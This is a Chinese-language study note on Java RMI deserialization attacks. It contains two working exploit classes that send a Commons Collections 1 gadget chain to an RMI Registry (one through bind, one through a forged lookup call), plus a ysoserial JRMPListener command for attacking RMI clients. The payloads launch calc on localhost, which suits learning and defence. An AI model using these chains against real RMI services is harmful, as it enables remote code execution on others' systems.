---
title: "RMI攻击方式"
slug: pmi6oqimy7xylwor
doc_id: 264343565
category: "漏洞研究"
path: "漏洞研究 / 组件 / RMI"
created: 2026-04-04 06:30
updated: 2026-09-03 08:25
words: 11001
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/pmi6oqimy7xylwor
---
# RMI的基本攻击方式
根据前篇RMI的原理，RMI总共有以下几种基本攻击方式

+ RMI client 打 RMI Registry
+ RMI Client 打 RMI Server
+ RMI Client

## 攻击RMI Registry
在前篇我们学习到了与注册中心交互有多种方式，如下：

+ bind
+ rebind
+ unbind
+ list
+ lookup

<font style="color:rgb(80, 80, 92);">这几种方法位于 </font>`<font style="color:rgb(83, 83, 96);">RegistryImpl_Skel#dispatch</font>`<font style="color:rgb(80, 80, 92);"> 中，如果存在对传入的对象调用 </font>`<font style="color:rgb(83, 83, 96);">readObject()</font>`<font style="color:rgb(80, 80, 92);"> 方法，则可以利用</font>

<font style="color:rgb(80, 80, 92);">除了 list 和 lookup 两个，其余的交互在 8u121 之后都是需要 localhost 的。</font>

### <font style="color:rgb(80, 80, 92);">通过bind/rebind攻击</font>
查看这两个方法的源码

bind：

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775285053641-9d88e229-9aa6-4b7b-b51e-3fc9f486ce40.png)

rebind：

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775285068100-0415778e-fc4f-4e9d-9647-9ef5afee216a.png)<font style="color:rgb(80, 80, 92);">这两个地方都是有反序列化的，进行反序列化的参数是参数名以及远程对象；这就和我们前面分析的通信原理过程结合起来了。</font>

<font style="color:rgb(80, 80, 92);">所以这个 bind 和 rebind 的服务端，就有概率可以作为反序列化攻击的一个入口类，如果服务端这里存在 CC 链相关的组件漏洞，那么就可以反序列化攻击</font>

<font style="color:rgb(80, 80, 92);">这里我们就利用cc1这条链子为例，原本cc1的链首诗是nvocationHandler.readObject()，现在我们要让RMI Registry 在处理客户端处理bind请求时，对请求中的恶意序列化数据执行readObject操作</font>

<font style="color:rgb(80, 80, 92);">从之前分析过的客户端操作中可以知道，客户端会接收到注册中返回的一个Proxy对象，最终会对这个Proxy对象执行readObject方法</font>

在Proxy对象中有一个我们非常熟悉的方法--newProxyInstance

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775287137249-aaabeac0-b27a-43b8-a172-d6d799ae3e86.png)

bind方法要求第二个参数必须是实现了java.rmi.Remote的接口，我们可以利用java的动态代理机制来构造一个实现了Remote接口的代理对象，也就是Proxy对象

这个Proxy对象最终会通过bind方法被发送给服务端，之后服务端进行反序列化，触发Proxy对象中的恶意执行链

```java
package moon5.fun.deser.rmi.Client;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.TransformedMap;

import java.lang.annotation.Target;
import java.lang.reflect.Constructor;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.Proxy;
import java.rmi.Remote;
import java.rmi.registry.LocateRegistry;
import java.rmi.registry.Registry;
import java.util.HashMap;
import java.util.Map;
import moon5.fun.ccTest;


public class RegistryAttackEXP {

    public static void main(String[] args) throws Exception {
        Transformer[] transformers = new Transformer[] {
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer(
                        "getMethod",
                        new Class[]{String.class, Class[].class},
                        new Object[]{"getRuntime", null}
                ),
                new InvokerTransformer(
                        "invoke",
                        new Class[]{Object.class, Object[].class},
                        new Object[]{null, null}
                ),
                new InvokerTransformer(
                        "exec",
                        new Class[]{String.class},
                        new Object[]{"calc"}
                )
        };
        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
        HashMap<Object, Object> hashMap = new HashMap<>();
        hashMap.put("value", "value");
        Map transformedMap = TransformedMap.decorate(hashMap, null, chainedTransformer);
        Class<?> clazz = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor<?> aihConstructor = clazz.getDeclaredConstructor(Class.class, Map.class);
        aihConstructor.setAccessible(true);
        Object o = aihConstructor.newInstance(Target.class, transformedMap);
        
        Registry registry = LocateRegistry.getRegistry("127.0.0.1",1099);
        InvocationHandler handler = (InvocationHandler) o;
        Remote remote = Remote.class.cast(Proxy.newProxyInstance(
                Remote.class.getClassLoader(),
                new Class[] { Remote.class },
                handler));
        registry.bind("test",remote);

    }

}

```

<font style="color:rgb(80, 80, 92);">Remote.class.cast 这里实际上是将一个代理对象转换为了 Remote 对象，因为</font><font style="color:rgb(80, 80, 92);"> </font>`<font style="color:rgb(83, 83, 96);">bind()</font>`<font style="color:rgb(80, 80, 92);"> </font><font style="color:rgb(80, 80, 92);">方法这里需要传入 Remote 对象。</font>

+ <font style="color:rgb(80, 80, 92);">rebind 的攻击也是如此，将 </font>`<font style="color:rgb(83, 83, 96);">registry.bind("test",remote);</font>`<font style="color:rgb(80, 80, 92);"> 替换为 </font>`<font style="color:rgb(83, 83, 96);">rebind()</font>`<font style="color:rgb(80, 80, 92);"> 方法即可。</font>

### 通过unbind/lookup攻击
#### 原理分析
unbind：

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775294470766-f587ea39-cdd0-4177-be18-4c607629f88e.png)

rebind：

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775294485520-91c8fc0b-3494-4435-9c90-5845ac4dc729.png)<font style="color:rgb(80, 80, 92);">因为 unbind 和 lookup 的最终利用和思想都是一样的，这里我们就只拿 lookup 这里来学习。</font>

<font style="color:rgb(80, 80, 92);">大致的思路还是和</font><font style="color:rgb(80, 80, 92);"> </font>`<font style="color:rgb(83, 83, 96);">bind/rebind</font>`<font style="color:rgb(80, 80, 92);"> </font><font style="color:rgb(80, 80, 92);">思路是一样的，但是 lookup 这里只可以传入</font><font style="color:rgb(80, 80, 92);"> </font>`<font style="color:rgb(83, 83, 96);">String</font>`<font style="color:rgb(80, 80, 92);"> </font><font style="color:rgb(80, 80, 92);">类型，这里我们可以通过伪造</font><font style="color:rgb(80, 80, 92);"> </font>`<font style="color:rgb(83, 83, 96);">lookup</font>`<font style="color:rgb(80, 80, 92);"> </font><font style="color:rgb(80, 80, 92);">连接请求进行利用，修改</font><font style="color:rgb(80, 80, 92);"> </font>`<font style="color:rgb(83, 83, 96);">lookup</font>`<font style="color:rgb(80, 80, 92);"> </font><font style="color:rgb(80, 80, 92);">方法代码使其可以传入对象。</font>

<font style="color:rgb(80, 80, 92);">我们可以利用反射来实现这种攻击。</font>

<font style="color:rgb(80, 80, 92);"></font>

<font style="color:rgb(80, 80, 92);">我们知道RMI通信原理中有个LiveRef，里面包装了远程对象的IP和端口，这个LiveRef被包装在里UniCastRef中，我们在调用远程方法的时候UniCastRef会把这个LiveRef和调用的方法参数一同打包发送给服务端，我们需要通过UnicastRef调用lookup方法与服务端进行通信连接。</font>

<font style="color:rgb(80, 80, 92);"></font>

<font style="color:rgb(80, 80, 92);">在这之前，我们需要知道RMI通信的底层到底干了什么？</font>

**<font style="color:rgb(80, 80, 92);">服务端：</font>**

<font style="color:rgb(80, 80, 92);">RMI底层在发布一个远程对象的时候会为这个对象创建一个UnicastServerRef实例，通过这个实例给客户端提过Stub代理对象。服务端在创建Stub实例时会把UnicastServerRef的父类，也就是UnicastRef中的部分特性以及LiveRef包装到Stub中。</font>![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775304410785-2dd0d8af-5d9f-4f72-beb3-52a369112500.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775304419417-2b4f20a5-5e24-42a5-b7c1-106019ed2e1b.png)

**客户端：**

当客户端通过Registry的lookup方法将这个Stub下载到本地时，会拿到一个Proxy对象，而这个Proxy对象里面包装的其实就是从服务端克隆过滤的UnicastRef。



知道了RMI底层的实际通信原理后，我们就可以通过反射去拿到UnicastRef实例，再通过UnicastRef直接操作请求，从而绕过JVM编译器和RMI代码对lookup参数类型的检查



#### EXP编写
首先我们需要获取UnicastRef实例，而UnicastRef被保存在RemoteObject这个基类中。

那么RemoteObject要怎么获取呢？

我们知道客户端会从Registry中获取一个Stub对象，而Stub继承与RemoteStub，RemoteStub继承与RemoteObject，所以我们可以通过这个Stub去获取RemoteObject

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775305506938-4ebdc33d-59e1-4bcf-a875-f08104b13dc5.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775305517923-3a9b015c-a478-4db3-a115-8f1701ffd938.png)

最后在通过RemoteObject基类中的私有变量ref获取RemoteRef，RemoteRef里面就存放着UnicastRef

```java
Field field_0 = registry.getClass().getSuperclass().getSuperclass().getDeclaredField("ref");
field_0.setAccessible(true);
UnicastRef unicastRef = (UnicastRef) field_0.get(registry);
```

接下来我们需要获取Stub中的operations属性

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775306258005-d4df8031-cd70-4d4c-ab4d-360038f3ec7e.png)

```java
Field field_1 = registry.getClass().getDeclaredField("operations");
field_1.setAccessible(true);
Operation[] opertions = (Operation[])field_1.(registry);
```

获取到operations后，我们需要去伪造lookup方法的传输信息

需要构造远程调用对象(var2)和参数输入流(var3)，因为这里的var3是个输入流，不会区分Object和String，所以可以绕过RMI的限制

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775307482743-b6b1eb51-70bf-47ab-aa41-f769daa00cbc.png)

之后我们通过UnicastRef.newCall()方法创建一个新的远程调用对象

obj传入Registry实例，ops传入Operation数组，opnum传入lookup方法的标识符2，hash闯入lookup方法的签名4905912898345647071L

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775306941779-60dee073-1fdc-4b6a-bf6c-86d1369c32b6.png)

```java
//创建远程方法调用实例
RemoteCall var2 = unicastRef.newCall((RemoteObject) registry, opertions, 2, 4905912898345647071L);
//获取输入流
ObjectOutput var3 = var2.getOutputStream();
//写入恶意动态代理对象
var3.writeObject(remote);
//将信息发送给服务端
unicastRef.invoke(var2);
```

**完整EXP**

```java
package moon5.fun.deser.rmi.Client;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.TransformedMap;
import sun.rmi.server.UnicastRef;

import java.io.ObjectOutput;
import java.rmi.server.Operation;
import java.lang.annotation.Target;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.Proxy;
import java.rmi.Remote;
import java.rmi.registry.LocateRegistry;
import java.rmi.registry.Registry;
import java.rmi.server.RemoteCall;
import java.rmi.server.RemoteObject;
import java.util.HashMap;
import java.util.Map;

public class RegistryAttackEXP02 {
    public static void main(String[] args) throws Exception {
        Transformer[] transformers = new Transformer[] {
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer(
                        "getMethod",
                        new Class[]{String.class, Class[].class},
                        new Object[]{"getRuntime", null}
                ),
                new InvokerTransformer(
                        "invoke",
                        new Class[]{Object.class, Object[].class},
                        new Object[]{null, null}
                ),
                new InvokerTransformer(
                        "exec",
                        new Class[]{String.class},
                        new Object[]{"calc"}
                )
        };
        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
        HashMap<Object, Object> hashMap = new HashMap<>();
        hashMap.put("value", "value");
        Map transformedMap = TransformedMap.decorate(hashMap, null, chainedTransformer);
        Class<?> clazz = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor<?> aihConstructor = clazz.getDeclaredConstructor(Class.class, Map.class);
        aihConstructor.setAccessible(true);
        Object o = aihConstructor.newInstance(Target.class, transformedMap);

        Registry registry = LocateRegistry.getRegistry("127.0.0.1", 1099);
        InvocationHandler handler = (InvocationHandler) o;
        Remote remote = Remote.class.cast(Proxy.newProxyInstance(
                Remote.class.getClassLoader(),
                new Class[]{Remote.class},
                handler
        ));
        //获取UnicastRef实例
        Field field_0 = registry.getClass().getSuperclass().getSuperclass().getDeclaredField("ref");
        field_0.setAccessible(true);
        UnicastRef unicastRef = (UnicastRef) field_0.get(registry);

        //获取operations
        Field field_1 = registry.getClass().getDeclaredField("operations");
        field_1.setAccessible(true);
        Operation[] opertions = (Operation[])field_1.get(registry);
        //创建远程方法调用实例
        RemoteCall var2 = unicastRef.newCall((RemoteObject) registry, opertions, 2, 4905912898345647071L);
        //获取输入流
        ObjectOutput var3 = var2.getOutputStream();
        //写入恶意动态代理对象
        var3.writeObject(remote);
        //将信息发送给服务端
        unicastRef.invoke(var2);

    }
}

```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775308096413-3ed7cfb2-2734-44f2-87d4-128f00018e9b.png)



## 攻击客户端
上篇我们分析过，如果客户端捕获到了异常，会执行UncastRef.unmarshalValue方法，其中存在了readObject方法

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775356713056-383deeb1-98bf-4c43-ab7e-6ca9c0b9554c.png)

### 注册中心攻击客户端
在五个通信方法中，除了unbind和rebind其他方法都会范湖序列化数据给客户端，<font style="color:rgb(80, 80, 92);">那么到了客户端就会进行反序列化，如果我们能控制注册中心的返回数据，那么就能实现对客户端的攻击</font>

<font style="color:rgb(80, 80, 92);">这里使用ysoserial的JRMPListener</font>

```java
java.exe -cp ysoserial-all.jar ysoserial.exploit.JRMPListener 1099 CommonsCollections1 calc
```

启动客户端

```java
public class RmiClient {
    public static void main(String[] args) throws Exception {
        //从注册器中获取远程对象
        Registry registry = LocateRegistry.getRegistry("127.0.0.1", 1099);
        registry.list();
    }
}
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775358401218-7a3f232f-67d6-4de8-add3-d1a44667ff86.png)

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775358392892-81334ee1-f7be-435a-83b6-a1438cd218cf.png)

## 
